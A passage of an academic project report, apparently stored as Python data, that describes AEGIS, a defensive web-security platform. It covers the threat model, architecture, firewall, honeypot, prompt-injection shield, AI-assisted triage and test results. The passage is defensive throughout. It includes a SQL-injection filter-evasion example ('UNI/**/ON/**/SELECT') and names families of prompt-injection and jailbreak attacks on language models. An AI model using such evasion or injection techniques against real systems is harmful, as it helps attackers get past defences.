("P", "The principal risks to the project and the platform, together with the mitigations adopted, are summarised in Table 2.2. The emphasis throughout is on failing safe and on making problems visible rather than hiding them."),
("TBL", ["Risk", "Impact", "Mitigation"], [
 ["Loss of a gateway", "Reduced capacity or outage", "Three-gateway cluster with leader election, health checks and automatic failover"],
 ["Compromised CDN edge", "Malicious content served to users", "Ed25519-signed assets; gateway verifies digest, signature and freshness before serving"],
 ["Tampering with audit history", "Loss of accountability", "Append-only Merkle transparency log with a signed tree head"],
 ["Cross-tenant data exposure", "Confidentiality breach", "Strict multi-tenant isolation enforced in every query and in the scanner"],
 ["Stolen mobile pairing code", "Unauthorised response actions", "Non-exportable device key; every command cryptographically signed"],
 ["New or unknown vulnerability", "Exploitable application", "Scanner proves findings and installs positive-security virtual patches automatically"],
 ["Secret leakage", "Key or password disclosure", "Secrets generated locally, kept out of source and logs"],
], "Table 2.2: Project and platform risks with their mitigations."),
("S", "2.7.1 Threat Model (STRIDE)"),
("P", "To reason about security risks systematically rather than anecdotally, the platform was analysed with the STRIDE threat-modelling method [41], which examines a system for six classes of threat: spoofing, tampering, repudiation, information disclosure, denial of service and elevation of privilege. Table 2.3 maps each STRIDE category to a concrete threat against AEGIS and the control that addresses it, every one of which is implemented in the platform rather than merely planned."),
("TBL", ["STRIDE category", "Example threat to AEGIS", "Implemented mitigation"], [
 ["Spoofing", "Impersonating an operator or a gateway", "Password plus FIDO2/WebAuthn passkey authentication; cryptographically signed mobile commands; gateway identity recorded in the shared database"],
 ["Tampering", "Altering content in transit or rewriting audit history", "Ed25519-signed assets verified at the gateway before an edge may serve them; append-only Merkle log with a signed tree head"],
 ["Repudiation", "Denying that an action was taken", "Every security event and administrative action appended to the tamper-evident transparency log"],
 ["Information disclosure", "Cross-tenant data exposure or secret leakage", "Strict multi-tenant isolation in every query; secrets generated locally and kept out of source and logs; support for externally managed secrets"],
 ["Denial of service", "Flooding a gateway or the origin with requests", "Inline per-source flood guard with automatic, time-bounded cluster-wide blocking; three-gateway failover"],
 ["Elevation of privilege", "A low-privileged user obtaining administrative rights", "Role-based access control enforced on the server side for every endpoint"],
], "Table 2.3: STRIDE threat model for AEGIS, mapping each threat class to an implemented control."),
("S", "2.7.2 Attack Surface and Trust Boundaries"),
("P", "The attack surface of AEGIS comprises its public data path (the load balancer and the request pipeline), its authenticated management API and console, the device-pairing channel used by the mobile responder, and the signed delivery path between the origin and its edges. Each is separated from the others by an explicit trust boundary. The data path trusts no request until the firewall has inspected it; the management API trusts no caller until it has been authenticated and authorised for the tenant and role in question; the delivery path trusts no edge to serve an asset until its digest, signature and freshness have been verified; and the mobile channel trusts no command that is not signed by a paired, non-exportable device key. Modelling these boundaries explicitly, in the manner recommended by Shostack [41], ensures that the mitigations in Table 2.3 are placed where trust actually changes rather than at an arbitrary network perimeter."),

("S", "2.8 System Design"),
("P", "The design of AEGIS is layered. At the edge of the system an HAProxy load balancer receives all traffic and forwards it to a cluster of three gateways, of which one is the elected leader. Each gateway hosts the request pipeline, the web application firewall, and the APIs that the console uses. Behind the gateways sit the protected applications, the signed content-delivery network formed by the origin and its edges, and the shared database that keeps every gateway's policy and state consistent. The overall arrangement of these components and the flow of data between them are shown in Figure 2.1."),
("FIG", "architecture", "Figure 2.1: High-level system architecture of AEGIS, showing the load balancer, gateway cluster, WAF, protected applications, signed CDN, shared database and transparency log.", 5486400, 3200400),
("P", "The persistent state of the platform is modelled relationally. An organisation owns networks, and a network owns assets; an organisation also owns applications that are protected by the gateways. Security activity is recorded as findings produced by scans, threats detected by the firewall, incidents opened in response, and audit entries for every action. The entity-relationship design that underlies this state is shown in Figure 2.2."),
("FIG", "erd", "Figure 2.2: Entity-relationship diagram of the AEGIS data model.", 5486400, 3291840),
("P", "The movement of a request through the system is summarised as a data-flow diagram in Figure 2.3. A request arrives at the load balancer, is routed to the active gateway, is inspected by the firewall, and is either blocked, producing a threat record and a transparency-log entry, or forwarded to the protected application, with static content served through the verified CDN path."),
("FIG", "dfd", "Figure 2.3: Data-flow diagram of request inspection and content delivery in AEGIS.", 5486400, 3291840),
("P", "Finally, the way different users interact with the platform is captured in the use-case diagram in Figure 2.4. A super-administrator manages tenants and the cluster; an organisation administrator manages that organisation's applications and policy; a security analyst inspects threats, runs scans, and resolves incidents; and a mobile responder pairs a device and issues signed response commands. The security-operations agent acts as an internal actor that watches events and proposes or takes permission-scoped actions."),
("FIG", "usecase", "Figure 2.4: Use-case diagram of the principal AEGIS actors and functions.", 5486400, 3657600),

# ===================== CHAPTER 3 =====================
("CH", 3, "System Architecture and Implementation"),

("S", "3.1 System Architecture"),
("P", "Architecturally, AEGIS is a set of cooperating services that share one database. The gateways are identical: each can serve the console, inspect traffic, and run the scanner, but only the elected leader performs singleton duties such as signing the transparency-log tree head and driving the security-operations agent. Leadership is decided by a term-based election with health checks, so that if the leader becomes unhealthy another gateway is promoted and the term number increases. The component arrangement and the responsibilities of each service are shown in Figure 3.1."),
("FIG", "component", "Figure 3.1: Component and deployment view of the AEGIS services and their shared database.", 5486400, 3200400),
("P", "The behaviour of the firewall is best understood as a sequence. When a request reaches the active gateway, the firewall first checks allow-list and health paths, then evaluates the request against its signatures and virtual patches; a match results in a block, a classified threat record, and an appended log entry, while a clean request is forwarded to the protected application. This sequence is shown in Figure 3.2."),
("FIG", "seq_waf", "Figure 3.2: Request-processing sequence of the web application firewall.", 5486400, 3291840),
("P", "High availability is also a sequence of interactions between the load balancer, the gateways, and the shared state. The load balancer health-checks the gateways continuously; when the active gateway stops responding, traffic is moved to a healthy standby and a new leader is elected, all without manual intervention. This failover sequence is shown in Figure 3.3."),
("FIG", "seq_failover", "Figure 3.3: Gateway health-check and automatic failover sequence.", 5486400, 3291840),
("P", "Content integrity is enforced on the delivery path. The origin signs each asset with its Ed25519 key and publishes the asset together with its digest and signature; before an edge is allowed to serve the asset, the gateway verifies the digest, the signature, and the freshness of the content, and falls back to another edge or to the origin if verification fails. This zero-trust delivery sequence is shown in Figure 3.4, and the structure of the tamper-evident log that records delivery and security events is shown in Figure 3.5."),
("FIG", "seq_cdn", "Figure 3.4: Zero-trust content signing and verification sequence.", 5486400, 3291840),
("FIG", "merkle", "Figure 3.5: Structure of the Merkle transparency log with its signed tree head.", 5486400, 2743200),

("S", "3.2 Core Implementation"),
("P", "The core implementation proceeded as a series of well-defined work items, each building on the last. The main items were:"),
("LIST", [
 "Data model and authentication: defining the multi-tenant SQLAlchemy models and implementing login, sessions and role-based access control.",
 "Gateway cluster: building the three-gateway topology with leader election, health checks and automatic failover behind HAProxy.",
 "Web application firewall: implementing the signature engine for injection, scripting, traversal and command attacks, with severity and MITRE ATT&CK mapping.",
 "Vulnerability scanner and auto-fix: crawling registered applications, proving findings with real payloads, and installing positive-security virtual patches on every gateway.",
 "Zero-trust CDN: signing assets at the origin with Ed25519 and verifying digest, signature and freshness at the gateway before an edge serves them.",
 "Transparency log: appending every event and action to a Merkle tree and signing the tree head on the leader.",
 "Security-operations agent and mobile responder: adding the rules-based analyst and the signed-command Android application.",
]),
("P", "The data model and authentication layer defines the multi-tenant schema with SQLAlchemy and enforces isolation in every query: each organisation owns its networks, assets, applications, users and policy, and a caller bound to one organisation can never read or affect another's rows. Sessions are established at login, and a role \u2014 analyst, organisation administrator or super-administrator \u2014 gates every endpoint through a single dependency so that authorisation is checked uniformly rather than per handler. Passwords are stored only as salted hashes, and the optional passkey layer described in Section 3.3 binds a public-key credential to the console's origin."),
("P", "The gateway cluster runs three identical gateway processes behind HAProxy. Each gateway periodically renews a lease and publishes a heartbeat in the shared database; a term-based election designates one leader, and health checks promote a new leader when the current one stops renewing its lease, incrementing the term so that a stale leader cannot resume. Because all gateways read policy from the same database and refresh it roughly once a second, a block or patch created on one gateway is enforced on all three within about a second, which is also how the inline denial-of-service guard propagates its automatic blocks cluster-wide."),
("P", "The web application firewall inspects each request against a signature engine covering SQL injection, cross-site scripting, path traversal and command injection, together with any virtual patches the scanner has installed. A detection is classified by severity and mapped to the corresponding MITRE ATT&CK technique before the request is blocked, a threat record is written, and an entry is appended to the transparency log; a clean request is forwarded to the protected application. A per-application sliding-window rate limiter and the inline denial-of-service guard sit in the same path, so that volumetric abuse is handled alongside signature detection."),
("P", "The vulnerability scanner crawls each registered application and proves findings with real payloads rather than by pattern-matching responses: it injects SQL-injection, cross-site-scripting, traversal, command-injection and open-redirect vectors, checks for default credentials, exposed files and weak security headers, and records each confirmed finding with its severity, CVSS score [27] and CWE identifier [28]. For every finding it installs a positive-security virtual patch on all gateways and then re-scans to confirm that the weakness is closed, so that remediation is demonstrated and not assumed."),
("P", "The zero-trust content-delivery path is implemented by having the origin sign each asset with its Ed25519 key and publish the asset together with its digest and signature. Before an edge is permitted to serve an asset, the gateway verifies the digest, the signature and the freshness of the content; if verification fails it falls back to another edge or to the origin, so a compromised or stale edge cannot deliver tampered content. The transparency log that records delivery and security events is an append-only Merkle tree whose root is recomputed on every append and whose signed tree head is produced by the leader, allowing any later modification, reordering or deletion of history to be detected."),
("P", "The administrative console presents all of these capabilities in one place. The command centre summarises the security posture, request volume, blocked attacks, open incidents and gateway health at a glance, as shown in Figure 3.6. The posture score is computed from open findings weighted by severity, and a virtual patch raises it as soon as it is applied."),
("FIG", "d_dashboard", "Figure 3.6: The AEGIS security command centre showing live cluster, traffic and incident data.", 5486400, 3429000),
("P", "The web application firewall page shows the signatures that are active, the virtual patches that the scanner has installed, and the IP blocks currently in force, with each tenant's enforcement mode. Because policy lives in the shared database, a block or a patch created on one gateway is enforced on all three. The firewall page is shown in Figure 3.7."),
("FIG", "d_waf", "Figure 3.7: The web application firewall and virtual-patching page.", 5486400, 3429000),
("P", "The vulnerability scanner crawls each registered application, injects real SQL-injection, cross-site-scripting, traversal, command-injection and open-redirect payloads, checks for default credentials, exposed files and weak headers, and then virtual-patches every finding on the gateways and re-scans to confirm. A completed scan with its findings and security score is shown in Figure 3.8."),
("FIG", "d_scanner", "Figure 3.8: The autonomous vulnerability scanner with automatic virtual patching.", 5486400, 3429000),

("S", "3.3 Advanced Security Capabilities"),
("P", "Beyond the core platform, AEGIS implements a set of advanced capabilities that align it with the standards and practices surveyed in the literature review. Each capability is a working, tested part of the system rather than a mock-up; where a capability depends on an external service or a platform component that is not present in a given environment, it is designed to remain dormant and to report its status honestly rather than to fabricate data. The principal advanced capabilities are described below."),

("S", "3.3.1 Threat Intelligence and IP Reputation"),
("P", "The platform builds a reputation dossier for every source address from its own security telemetry, aggregating the events a source has generated across all tenants into an explainable verdict \u2014 benign, low, suspicious or malicious \u2014 together with the MITRE ATT&CK techniques observed, the tenants targeted and the first and last time the source was seen. This cross-tenant view, shown in Figure 3.9, lets an analyst reason about an attacker's behaviour rather than about isolated requests. The reputation engine can optionally be enriched by external threat-intelligence feeds (AbuseIPDB [29] and AlienVault OTX [30]): when an API key is configured, a source's reputation is augmented with third-party confidence scores; when no key is present the integration remains dormant and contributes nothing, so the platform never displays external data it did not actually receive."),
("FIG", "d_threatintel", "Figure 3.9: The threat-intelligence and IP-reputation console, showing per-source dossiers and external-feed status.", 5486400, 3429000),
("P", "Alongside the deterministic reputation dossier, the platform includes an advisory machine-learning analyzer that profiles attacker behaviour, realising the anomaly-detection approach reviewed in Section 2.2.11. For each source address seen in recent security events it derives a behavioural feature vector \u2014 the number of events, the count of distinct attack techniques, the number of distinct paths probed, the mean severity, the proportion of requests blocked, and the request burst rate \u2014 with the heavy-tailed counts log-scaled so that one noisy source cannot dominate. When scikit-learn is available and enough distinct sources are present, the analyzer fits an Isolation Forest [34] and ranks each source by how anomalous it is relative to the rest of the traffic; otherwise it falls back to a robust median-and-MAD z-score so that a result is always produced. Two properties, drawn directly from the literature, are enforced in the design: the analyzer is advisory only \u2014 it never blocks or changes policy, which remains the deterministic firewall's responsibility \u2014 and every flagged source carries an explainable, human-readable reason, so that an analyst can see why it was ranked as it was. This keeps a human in control of any consequential decision while still surfacing novel, low-and-slow behaviour that signatures alone would miss."),

("S", "3.3.2 Security Orchestration and Automated Response (SOAR)"),
("P", "Following the SOAR model surveyed in Section 2.2.6, AEGIS lets an administrator define response playbooks that watch for a condition \u2014 for example a burst of blocked requests from one source, or a spike in a particular attack class \u2014 and then take a bounded, auditable action such as blocking the source for a set period. Playbooks are configured per application and can be enabled, disabled or overridden individually. Every automated action is written to the Merkle transparency log with its triggering rule, so that automation is always attributable. The SOAR configuration and its recent actions are shown in Figure 3.10."),
("FIG", "d_soar", "Figure 3.10: The SOAR automated-response page with its configurable playbooks.", 5486400, 3429000),

("S", "3.3.3 Passwordless Authentication with Passkeys"),
("P", "To strengthen operator access, AEGIS implements the W3C Web Authentication standard described in Section 2.2.7. An operator can register one or more platform-bound passkeys and subsequently sign in without a password, using the authenticator's public-key credential; a conventional password remains available as a fallback. Because the private key never leaves the authenticator and the credential is bound to the platform's origin, this defends the console against phishing and credential theft. The passkey registration and sign-in flow is shown in Figure 3.11."),
("FIG", "d_passkey", "Figure 3.11: Passwordless passkey (WebAuthn) registration for console operators.", 5486400, 3429000),

("S", "3.3.4 Inline Denial-of-Service Protection"),
("P", "The gateways include an inline denial-of-service guard that complements the firewall's per-application rate limiter. The guard observes the request rate from each source within a sliding window and, when a source crosses a configurable threshold, records it once and installs a cluster-wide block through the shared database, so that every gateway refuses the abusive source within approximately one second rather than each gateway reacting independently. The threshold, window and block duration are tunable from the console, and the automatic blocks appear in the firewall and audit views like any other action. This provides application-layer volumetric protection that was previously listed only as future work."),
("P", "The distinction between the layers of a denial-of-service attack, introduced in Section 2.2.9, clarifies what this guard does and does not do. Table 3.1 maps the conventional attack layers to the platform's response. The guard operates at the application layer, where it can observe and throttle request floods from individual sources; it does not, and cannot, absorb a layer-3 or layer-4 volumetric flood that saturates the upstream link before traffic reaches the gateway, which remains the responsibility of the network provider. The platform is deliberately explicit about this boundary rather than claiming a protection it cannot deliver on a single host."),
("TBL", ["Attack layer", "Example", "AEGIS response"], [
 ["Layer 3 (network)", "ICMP / IP volumetric flood", "Out of scope \u2014 assumed handled upstream by the network provider"],
 ["Layer 4 (transport)", "SYN / UDP flood", "Out of scope \u2014 assumed handled upstream; connection state not terminated at the app"],
 ["Layer 7 (application)", "HTTP request flood", "Inline per-source sliding-window guard with automatic cluster-wide blocking"],
 ["Application abuse", "Credential stuffing, scraping", "Per-application rate limiting, reputation and anomaly scoring, honeypot decoys"],
], "Table 3.1: Denial-of-service attack layers and the corresponding AEGIS response, with upstream-dependent layers shown honestly as out of scope."),

("S", "3.3.5 Live Compliance Posture"),
("P", "AEGIS presents a live compliance dashboard that maps the platform's actual runtime state to the NIST Cybersecurity Framework 2.0 and to OWASP controls, as introduced in Section 2.2.8. Each control is evaluated against real signals \u2014 whether applications are in enforcing mode, whether scans have run, how many operators use multi-factor or passkey authentication, whether the transparency log verifies, and so on \u2014 and is reported as pass, partial or fail with the evidence that produced the verdict. The dashboard deliberately shows genuine gaps rather than a uniformly green result, so that it functions as an honest posture assessment. It is shown in Figure 3.12."),
("FIG", "d_compliance", "Figure 3.12: The live compliance dashboard mapping real platform state to NIST CSF and OWASP controls.", 5486400, 3429000),

("S", "3.3.6 Observability: Metrics and Distributed Tracing"),
("P", "For operational visibility the platform exposes a Prometheus-format metrics endpoint that publishes the security posture score, request and block counters, open incidents and findings, active IP blocks and per-gateway health, together with a ready-made Grafana dashboard. The endpoint is protected by the administrator bearer token. In addition, an opt-in OpenTelemetry tracing path can be enabled by configuration: when an OTLP endpoint is set, each gateway instruments its request handling so that every request becomes a span with its route, method and status, and the W3C trace context is propagated across the cluster. When tracing is not configured it imposes no overhead. Together these implement the observability practices surveyed in Section 2.2.8."),

("S", "3.3.7 Cloud-Native Deployment and Operations"),
("P", "The platform is packaged for cloud-native deployment with a complete set of Kubernetes manifests and a parameterised Helm chart that together provision the gateway cluster, the database, the services and their configuration. Database schema changes are managed with Alembic migrations generated from the data model, so that a deployment can be upgraded in a controlled, reversible way rather than by recreating the schema. Secrets can be supplied as a chart-managed secret for development or, for production, through externally managed mechanisms \u2014 Bitnami Sealed Secrets [31], the External Secrets Operator [32], or file-mounted secrets \u2014 so that no cleartext secret need ever be committed. A continuous-integration pipeline runs the automated test suite, the console build, the manifest validation and the migration check on every change."),

("S", "3.3.8 Mobile Responder"),
("P", "The AEGIS Responder is a companion Android application, built with Capacitor, that lets an analyst act on the move. A device is paired to the platform with a short-lived code, after which it holds a non-exportable key and issues cryptographically signed response commands, so that a stolen pairing code alone cannot authorise actions. The application is prepared for release signing so that it can be distributed as a signed package. The mobile responder is shown in Figure 3.13."),
("FIG", "d_mobile", "Figure 3.13: The AEGIS Responder Android application for signed response actions.", 5486400, 3429000),

("S", "3.3.9 Deception and Active Defence (Honeypot)"),
("P", "AEGIS augments its passive defences with an active-defence layer based on the deception principle discussed in Section 2.2.13. The platform matches every proxied request against a catalogue of roughly fifty decoy paths that no legitimate client of a protected application would ever request \u2014 exposed secret files such as the environment file, version-control directories, administrative panels, database backups and well-known web-shell locations. A request for any of them is, by construction, reconnaissance, so the source is treated as confirmed-malicious: it is blocked across the whole gateway cluster through a time-bounded entry in the shared database, a critical event mapped to the MITRE ATT&CK active-scanning technique is appended to the transparency log, and a deception incident is opened and de-duplicated per source address. The attacker receives an ordinary \u2018not found\u2019 response, so the trap is indistinguishable from a missing page, and traffic from the platform's own authorised scanner is exempt. The decoy-matching logic is pure and covered by unit tests, while the cluster-wide blocking and incident creation are exercised end-to-end against a running gateway."),
("S", "3.3.10 Real-Time Alerting and Notifications"),
("P", "So that high-severity events reach responders without their having to watch the console, AEGIS includes an outbound alerting engine built on the incident-response and alerting model of Section 2.2.14. It can deliver an alert to a generic JSON webhook, to a Slack-compatible webhook, or by SMTP e-mail, with the destinations configured per platform. The engine is opt-in and dormant by default, so the platform behaves exactly as before until a channel is configured; it is severity-gated, dispatching only events at or above a configurable floor; and it is fail-soft, so that a slow or failing channel is caught and reported per channel and never delays the request path. Crucially, the SMTP password is never stored in the platform's configuration nor returned by its API: it is read from an environment secret at send time, so the alerting configuration can be inspected freely without exposing a credential. The dispatch path is fully unit-tested with an injected transport, and the configuration endpoint is tested to confirm that it never discloses the password."),

("S", "3.3.11 Security Response Headers and Content Security Policy"),
("P", "Beyond inspecting requests, AEGIS hardens the responses it returns to clients through a configurable security-header engine applied on the delivery path. Operators choose a baseline or a strict profile, each of which sets the modern browser-security headers \u2014 content-type options, frame options, a referrer policy and a restrictive permissions policy \u2014 and, over HTTPS, HTTP Strict Transport Security. For HTML responses the engine builds a nonce-based Content Security Policy: a fresh random nonce is minted for every response, written into the policy, and injected into the page's own inline script and style elements, so that a strict policy mitigates cross-site scripting without breaking the application it protects. The engine also strips server banners that would otherwise disclose the upstream software and removes wildcard cross-origin headers. The transformation is a pure function of its inputs and its nonce and is covered by unit tests, and its effect on a proxied response is also verified end-to-end."),
("S", "3.3.12 SIEM Export and Log Forwarding"),
("P", "Security teams correlate events across many tools in a Security Information and Event Management platform rather than examining each product in isolation, as discussed in Section 2.2.14. AEGIS supports this in two ways. Its events can be exported on demand in two machine-readable formats \u2014 the ArcSight Common Event Format understood by most such platforms, with correct header and extension escaping and a standard severity mapping, and newline-delimited JSON for ingestion into a log pipeline \u2014 scoped to the requesting tenant and delivered as a downloadable file. In addition, an optional and dormant-by-default forwarder can push each event to a collector over the syslog protocol as it occurs, framed according to the standard and carrying the same Common Event Format payload; it is severity-gated and fail-soft, so that a slow or unreachable collector never delays the request path. The formatters are pure functions tested directly, and the forwarder's transport is injectable so that forwarding is tested without the network."),
("S", "3.3.13 Service Accounts and Scoped API Keys"),
("P", "To let other systems integrate with the platform without reusing an operator's interactive session, AEGIS issues service-account API keys. A key is shown to the client exactly once at creation; thereafter the platform stores only a cryptographic hash of its secret, with a short public prefix held separately so that the right record can be found in a single indexed lookup before a constant-time comparison, which means that a disclosure of the database never reveals a usable key. Each key carries a role that can never exceed that of its creator, an optional set of fine-grained scopes and an optional expiry, and it can be revoked at any time. A request authenticated by such a key is subject to the same role-based access control as a user, and scope checks further restrict what it may do. The key table is provisioned by a database migration, and the full life cycle \u2014 creation, hashed storage, scoped authentication and revocation \u2014 is covered by tests."),
("S", "3.3.14 Operationalised Anomaly Model (MLOps)"),
("P", "The attacker-anomaly analyser described earlier fits its model on demand, which suits an interactive report but is not how a model is operated in production. AEGIS therefore adds a small model-operations layer around the same Isolation Forest. A training step fits the model on a batch of behavioural feature vectors and persists it to disk together with a model card recording the algorithm, its parameters, the size of the training set, the feature names, a cryptographic digest of the serialised model and a decision threshold. Each trained model is written as a distinct version, with an atomically updated pointer to the active one and a short version history, so that a fresh process can load the current model and serve predictions without retraining. This separates training from inference, makes the model auditable and reproducible, and remains advisory: scoring never blocks. The layer degrades cleanly when the optional machine-learning libraries are absent, reporting its unavailability rather than failing, and its train, persist, reload and score cycle is tested."),
("S", "3.3.15 Bot and Automation Detection"),
("P", "Much hostile and wasteful traffic comes not from browsers but from automated clients, as noted in Section 2.2.10. AEGIS classifies each request from its User-Agent and the set of headers a genuine browser almost always sends, placing the client into one of a small number of categories \u2014 browser, declared search-engine crawler, command-line tool, headless browser or otherwise suspicious automation \u2014 each with an explicit list of reasons and a confidence. The policy is deliberately three-state: disabled, monitor or block. In monitor mode the verdict is only recorded, so that an operator can measure false positives before enforcing, while in block mode the configured categories are refused and declared good crawlers are spared by default. The classifier is honest about its limits, treating its output as a category and a confidence rather than a certainty, because any header can be forged. It is enforced inline in the data plane and covered by unit and end-to-end tests."),
("S", "3.3.16 Stateless Access Tokens (JWT)"),
("P", "Alongside interactive sessions, signed mobile commands and API keys, AEGIS supports a fourth, stateless authentication path based on JSON Web Tokens for service-to-service calls. An authenticated caller can mint a short-lived token that carries its role and tenant; any gateway in the cluster can then verify the token with a shared secret and no database lookup. The implementation uses the HS256 algorithm and is deliberately minimal and free of external dependencies; critically, its decoder accepts only that algorithm and rejects the \u2018none\u2019 algorithm and any substitute, closing the well-known algorithm-confusion downgrade, while signature comparison is constant-time and the expiry and not-before claims are enforced. A token may be minted with narrower scopes than the caller itself holds. The codec's security properties \u2014 rejection of tampering, of a wrong key, of algorithm confusion and of expiry \u2014 are tested directly, and token issue and stateless use are tested end-to-end."),
("S", "3.3.17 Signed Backup and Disaster Recovery"),
("P", "A recovery path is only as trustworthy as the integrity of the backup it restores from, a property that is often overlooked. AEGIS exports its configuration \u2014 platform settings, protected-application definitions and the IP blocklist \u2014 as a single envelope sealed with a keyed hash over a canonical serialisation. On restore, the signature is verified in constant time before anything is applied, so that a tampered, unsigned or wrong-key backup is refused outright rather than silently imported, and a valid backup is applied within a single transaction before the caches are refreshed. The scope is stated honestly as configuration rather than business event data. The sealing and verification functions hold no database state and are tested directly, including the rejection of tampering and of a wrong key, and the export-and-restore cycle is tested end-to-end."),
("S", "3.3.18 Policy-as-Code Detection Engine"),
("P", "Finally, AEGIS lets operators express their own detection and access rules as data \u2014 versioned, reviewable and testable in the same way as code \u2014 to complement the built-in firewall signatures. Each rule combines a set of conditions on the request (its method; its path by prefix, wildcard or regular expression; the presence, absence or value of a header; a substring of the query string or User-Agent; and source-address ranges to include or exclude) with an action of block or monitor; the conditions within a rule are combined conjunctively and the rules are evaluated together. A rule whose regular expression or address range fails to compile is reported as an explicit error and left disabled, and the configuration endpoint refuses to store a ruleset that contains such an error, so that a broken policy can neither fail open silently nor be saved. The engine is evaluated inline in the data plane, a blocking decision refusing the request and a monitoring decision merely recording it, and a dry-run endpoint lets an operator test the active policy against a sample request without affecting live traffic. Rule matching, compile-error handling, data-plane enforcement and the dry run are all tested."),
("S", "3.3.19 Artificial Intelligence for Defence"),
("P", "Beyond the signature- and rule-based controls above, AEGIS adds a small set of machine-learning and large-language-model capabilities that complement, rather than replace, the deterministic defences. Each is designed to degrade gracefully: where a trained model or an external model is unavailable the platform falls back to an explainable rule-based path, so that the feature always has a defined behaviour and never fabricates a result. All four are advisory or operator-gated by default, and none of them weakens an existing control."),
("S", "3.3.20 Supervised AI Web-Application Firewall"),
("P", "Signature firewalls match known patterns and can be evaded by obfuscation \u2014 for example, interrupting a SQL keyword with inline comments so that \u2018UNION SELECT\u2019 is written \u2018UNI/**/ON/**/SELECT\u2019 and no longer matches a word-boundary signature. To catch such variants AEGIS trains a supervised classifier on a labelled corpus of malicious and benign request payloads, using a character n-gram representation (a hashing vectoriser over two- to five-character sequences) and a logistic-regression estimator with balanced class weights [49]. The corpus deliberately includes evasive attacks and \u2018hard\u2019 benign strings \u2014 ordinary text that merely contains security keywords such as \u2018select a plan\u2019 or \u2018password manager\u2019 \u2014 so that the model learns to separate structure from vocabulary. The classifier is evaluated on a held-out, stratified split and the measured precision, recall and F\u2081 are recorded in a signed model card alongside a SHA-256 of the trained artefact; the operator sees these figures before enabling the model. In production it runs after the signature firewall, in a monitor or block mode chosen by the operator, and if scikit-learn is absent it falls back to a transparent weighted-lexical score so that the defence still functions. This approach follows the established line of work on learning-based detection of web attacks [50]."),
("S", "3.3.21 Prompt-Injection Shield for AI Endpoints"),
("P", "As applications increasingly place a large language model behind a web endpoint, a new class of attack becomes relevant: prompt injection, in which crafted input attempts to override the model's instructions, extract its system prompt or jailbreak its safeguards. The OWASP Top 10 for Large Language Model Applications ranks prompt injection as the foremost risk in this category [48], and a firewall tuned for SQL injection and cross-site scripting does not look for it. AEGIS therefore adds an AI Shield that inspects requests bound for configured AI endpoint paths and scores them against weighted families of injection and jailbreak patterns \u2014 instruction override, role manipulation, system-prompt leakage, chat-template delimiter injection and data exfiltration. The score is fully explainable, every contributing family is reported, and the shield only examines the endpoints an operator designates, so ordinary traffic is untouched. Like the other controls it offers an off, monitor or block mode and emits an event on each detection."),
("S", "3.3.22 Detection-Rule Copilot"),
("P", "Writing a correct detection rule requires knowing the exact grammar of the policy engine of Section 3.3.18. The detection-rule copilot lets an operator describe a threat in plain Arabic or English and proposes a candidate rule in that grammar. Where an external model is configured the description is sent to Claude with a strict instruction to emit only valid rule fields and to invent no address or path that the description does not imply; otherwise a deterministic extractor derives the methods, paths, file globs, user-agent tokens, address ranges and intended action directly from the text. Crucially, the proposal is never trusted blindly: every candidate is compiled by the real policy engine and can be dry-run against sample requests before an operator chooses to enforce it, so a malformed or over-broad suggestion is caught before it can affect traffic. The copilot only suggests; enforcing a rule remains a separate, authenticated action."),
("S", "3.3.23 AI Incident Triage"),
("P", "When the platform opens an incident it records a title, a severity and a timeline, but an analyst must still read the underlying events to understand what happened. The triage capability turns those events into a concise summary, a severity assessment and concrete recommended actions, in both Arabic and English. The facts handed to the summariser are event metadata only \u2014 the kinds of event, the MITRE ATT&CK techniques observed, the source addresses, the counts and the time window \u2014 never credentials or secrets. Where a model is configured, Claude is asked to summarise and recommend using only those facts and to return structured output; any malformed response falls back to a deterministic template built from the same facts, so triage is always available and always grounded in real data rather than invented narrative. The triage is advisory: it explains and recommends, it never acts on its own."),
("S", "3.4 Testing and Verification"),
("P", "Verification was treated as a first-class activity throughout the project rather than as a final step, in keeping with the methodology described in Section 2.1. Testing was carried out at three complementary levels: an automated unit and integration test suite, a set of end-to-end resilience and security experiments, and a live verification tool and red-team demonstration run against a running deployment. The aim at every level was to keep the claims in this report grounded in observed behaviour."),
("P", "At the first level, the platform is covered by an automated test suite executed with the pytest framework. The suite exercises authentication and role-based access control, multi-tenant isolation, the firewall signatures, the scanner and automatic virtual patching, the transparency log, the metrics and compliance endpoints, the inline denial-of-service guard, the deception honeypot and outbound alerting, the response-hardening and Content Security Policy engine, the SIEM export and log forwarding, the service-account API keys, the stateless access tokens, the bot-detection engine, the persisted anomaly model, the signed backup and restore, the policy-as-code engine, the external threat-intelligence parsing, the database migrations and the file-mounted secret loading, among others. The suite currently collects one hundred and seventy-eight tests across thirty-five modules, of which one hundred and seventy-three pass and five are skipped; the five skipped are end-to-end console tests that run only when a live browser target is configured, and a representative run completed in approximately fifty-two seconds with no failures. Table 3.2 breaks the passing tests down by functional area."),
("TBL", ["Functional area", "Tests"], [
 ["Cryptographic signing, Merkle log and content verification", "28"],
 ["Core platform, authentication and multi-tenant isolation", "22"],
 ["Configuration hardening and secure defaults", "9"],
 ["Cluster consensus, leader election and failover", "7"],
 ["Passwordless authentication (FIDO2/WebAuthn passkeys)", "6"],
 ["Mobile responder and signed commands", "6"],
 ["SOAR automated response playbooks", "6"],
 ["Response hardening and Content Security Policy", "6"],
 ["AI prompt-injection shield for AI endpoints", "6"],
 ["AI detection-rule copilot (rule generation)", "6"],
 ["Threat intelligence, reputation and ML anomaly scoring", "9"],
 ["Machine-learning WAF payload classifier", "5"],
 ["AI incident triage and auto-summary", "4"],
 ["DDoS guard, live event stream and proxy/IP handling", "9"],
 ["SIEM export and log forwarding (CEF / syslog / JSON lines)", "4"],
 ["Stateless access tokens (JWT)", "4"],
 ["Active defence: deception honeypot", "4"],
 ["Bot and automation detection", "4"],
 ["Outbound alerting (webhook / SMTP)", "4"],
 ["Policy-as-code detection engine", "4"],
 ["Service accounts and scoped API keys", "3"],
 ["Signed backup and restore (disaster recovery)", "3"],
 ["Persisted anomaly model (MLOps)", "3"],
 ["File-mounted secret loading", "3"],
 ["Observability, compliance and database migrations", "7"],
 ["End-to-end resilience experiment driver (E1\u2013E10)", "1"],
], "Table 3.2: Automated test suite broken down by functional area (173 passing tests; a further five end-to-end console tests are skipped unless a live browser target is configured)."),
("P", "At the second level, a suite of ten resilience and security experiments injects real faults into a running laboratory cluster and measures the outcome. These experiments, summarised in Table 3.3, cover content-delivery failover, content tampering, invalid signatures, replay and downgrade attacks, single and cascading gateway failover, split-brain avoidance, simultaneous multi-component failure, load with and without verification, and audit-log integrity. Each experiment reports measured metrics \u2014 availability, detection and failover times, continuity and throughput \u2014 so that resilience is quantified rather than asserted."),
